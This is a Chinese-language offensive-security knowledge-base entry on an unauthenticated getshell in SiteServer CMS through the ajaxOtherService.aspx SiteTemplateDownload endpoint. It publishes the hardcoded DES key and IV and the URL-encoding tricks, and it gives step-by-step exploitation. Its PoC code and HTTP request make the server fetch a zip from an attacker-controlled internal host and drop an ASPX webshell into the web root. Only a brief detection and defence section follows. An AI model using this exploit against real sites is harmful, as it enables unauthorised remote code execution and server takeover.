---
id: web-generic-file-upload-siteserver-ajaxotherservice-template-download-aspx
title: SiteServer ajaxOtherService SiteTemplateDownload 未授权远程模板下载：DES 加密 downloadUrl + 字符替换，zip 解压 SiteFiles/SiteTemplates 落 aspx
type: scenario
domain: web
path: web/generic/file-upload
technique: siteserver-template-download-des-url-aspx
tags:
- siteserver
- dotnet
- file-upload
- template-download
- des
- aspx
- webshell
- iis
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:37:17+08:00'
  notes: 已对照原文+图12/13/14/15核对：ajaxOtherService.aspx?type=SiteTemplateDownload 未授权调用（原文全程未登录 SiteServer 后台即成功，属推断但合理）、downloadUrl DES-CBC（key vEnfkn16...前8字节、IV 1234567890ABCDEF）后 0add0/0equals0/0and0/0question0/0slash0 替换、directoryName=test233、响应『站点模板下载成功』、访问 /SiteFiles/SiteTemplates/test233/include.aspx 得 ASPXSpy（图14/15）均与原文一致；图12/13 显示 raw.githubusercontent/fastgit 直连失败后再把 zip 放 10.10.1.47:12345 下发，与卡中不出网变体一致。dedup_review 成立：既有 siteserver-template-zip-aspx 卡需后台管理员导入，本卡为未授权 API+加密 URL，触发/PoC 不同。原文 5.x 为引用资料版本非明确受影响区间，affected_versions 不设。PoC 未复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-siteserver-ajaxotherservice-template-download-aspx/
draft: false
kb_aliases:
- SiteServer 远程模板下载 Getshell
- ajaxOtherService SiteTemplateDownload
- SiteServer downloadUrl DES
- SiteFiles SiteTemplates include.aspx
- SiteServer 未授权 getshell
---

## 一句话结论

SiteServer 的 `/SiteServer/Ajax/ajaxOtherService.aspx?type=SiteTemplateDownload` 接口无需登录即可让服务器下载一个远程 zip 并解压到 `SiteFiles/SiteTemplates/<directoryName>/`；`downloadUrl` 只是 DES-CBC 加密后做了一套字符替换（`+`→`0add0`、`=`→`0equals0`、`&`→`0and0`、`?`→`0question0`、`/`→`0slash0`），用硬编码密钥加密自己的 zip（内含 `include.aspx` 木马）地址后提交，即可在 Web 可访问目录落地可执行 aspx，访问 getshell。

## 原理

- SiteServer 的模板下载功能为方便导入远端模板，允许通过 `downloadUrl` 指定远程 zip；接口从 query/post 读取 `type=SiteTemplateDownload`、`userKeyPrefix`、`downloadUrl`、`directoryName` 后下载并解压。
- `downloadUrl` 的参数值不是明文 URL，而是对 URL 做 DES 加密：密钥取硬编码 `vEnfkn16t8aeaZKG3a4Gl9UUlzf4vgqU9xwh8ZV5` 的前 8 字节，IV 为 `12 34 56 78 90 AB CD EF`，DES-CBC 加密后 Base64；随后把 Base64 中的 `+`、`=`、`&`、`?`、`/` 替换成 `0add0`、`0equals0`、`0and0`、`0question0`、`0slash0`，避免 URL 特殊字符问题。
- 服务端用同一密钥解密并下载，解压目录固定为站点根下 `SiteFiles/SiteTemplates/<directoryName>/`；IIS 对 `.aspx` 有脚本映射，因此压缩包内的 aspx 木马解压即可执行。
- 整个过程没有鉴权，只需要目标服务器能访问 `downloadUrl`；如果目标不出网，可把 zip 托管在已控的内部 Web 服务器（原文放在入口机 `10.10.1.47:12345`）上再下发。
- 为什么成立：下载与解压流程信任服务端解密后的 URL，且解压时不校验包内文件类型；模板目录位于 Web 根下可执行。

## 触发条件

- 目标为 SiteServer CMS（原文 5.x），`ajaxOtherService.aspx` 可访问且模板下载功能未禁用。
- 目标服务器能访问攻击者指定的 `downloadUrl`（可出网，或下载源位于目标内网可达主机）。
- `SiteFiles/SiteTemplates/` 位于 Web 根且 IIS 允许 aspx 执行，目录可写。
- 攻击者能生成合法 DES 加密串（密钥/IV 如上）。

## 利用步骤

1. 准备 `poxteam.zip`：内含 `include.aspx`（aspx 木马）等文件；把 zip 放到目标可达的 HTTP 服务（内网入口机或公网 VPS）。
2. 用硬编码密钥与 IV 对 zip 的 URL 做 DES-CBC 加密并 Base64。
3. 对 Base64 结果做字符替换：`+`→`0add0`、`=`→`0equals0`、`&`→`0and0`、`?`→`0question0`、`/`→`0slash0`。
4. 请求 `GET /SiteServer/Ajax/ajaxOtherService.aspx?type=SiteTemplateDownload&userKeyPrefix=test&downloadUrl=<替换后的串>&directoryName=test233`。
5. 响应 `站点模板下载成功` 后访问 `http://target/SiteFiles/SiteTemplates/test233/include.aspx`，用 ASPX 大马/冰蝎执行命令。
6. 若目标不出网，先把 zip 上传到已控内部主机并起 Web 服务，再用内网 URL 生成加密串。

## PoC

```csharp
// DES-CBC 加密 downloadUrl（密钥取前 8 字节，IV 固定）
var key = "vEnfkn16t8aeaZKG3a4Gl9UUlzf4vgqU9xwh8ZV5";
byte[] iv = { 0x12,0x34,0x56,0x78,0x90,0xAB,0xCD,0xEF };
var des = new DESCryptoServiceProvider();
var enc = des.CreateEncryptor(Encoding.UTF8.GetBytes(key.Substring(0,8)), iv);
// 对 "http://10.10.1.47:12345/poxteam.zip" 加密并 Base64
```

```python
s = base64_ciphertext.replace("+", "0add0").replace("=", "0equals0").replace("&", "0and0").replace("?", "0question0").replace("/", "0slash0")
```

```http
GET /SiteServer/Ajax/ajaxOtherService.aspx?type=SiteTemplateDownload&userKeyPrefix=test&downloadUrl=ZjYIub0slash0YxA050add0dg8BqV7gX0slash00slash0DhYyedHPT79r6KQFp5dKGh7t0slash03uUZA0equals00equals0&directoryName=test233 HTTP/1.1
Host: target
```

响应 `{"resultMessage":"站点模板下载成功，请到站点模板管理中查看。","errorMessage":""}`，随后访问解压出的 aspx。原文在目标环境完成 getshell；PoC 未在本机复跑。

## 变体与关联

- **后台导入变体**：已有卡 [[web-generic-file-upload-siteserver-template-zip-aspx]] 覆盖登录后台「导入站点模板」上传 zip 的方式；本卡是未授权 API + 加密 URL，无需后台账号。
- **同类 CMS 模板下载**：其他支持远程模板/主题下载的 CMS 也可能存在类似「URL 加密但密钥硬编码」的问题；重点审计下载→解压→Web 目录链路。
- **关联**：[[web-dotnet-siteserver-webconfig-connectionstring-des-decrypt-sa]]（同一硬编码 DES 体系用于解密配置连接串）。
- 边界：目标出网受限且无内网托管点、模板下载功能关闭、解压目录不可执行时失败。

## 检测与防御

- 检测：`ajaxOtherService.aspx` 出现 `SiteTemplateDownload` 请求；`SiteFiles/SiteTemplates/` 下新增 aspx/ashx 文件；服务器向外部发起 zip 下载。
- 防御：模板下载接口加鉴权与来源白名单；禁止从任意 URL 下载；解压时校验文件类型并移除脚本后缀；模板目录移出 Web 根或禁止脚本执行；轮换/移除硬编码加密密钥。
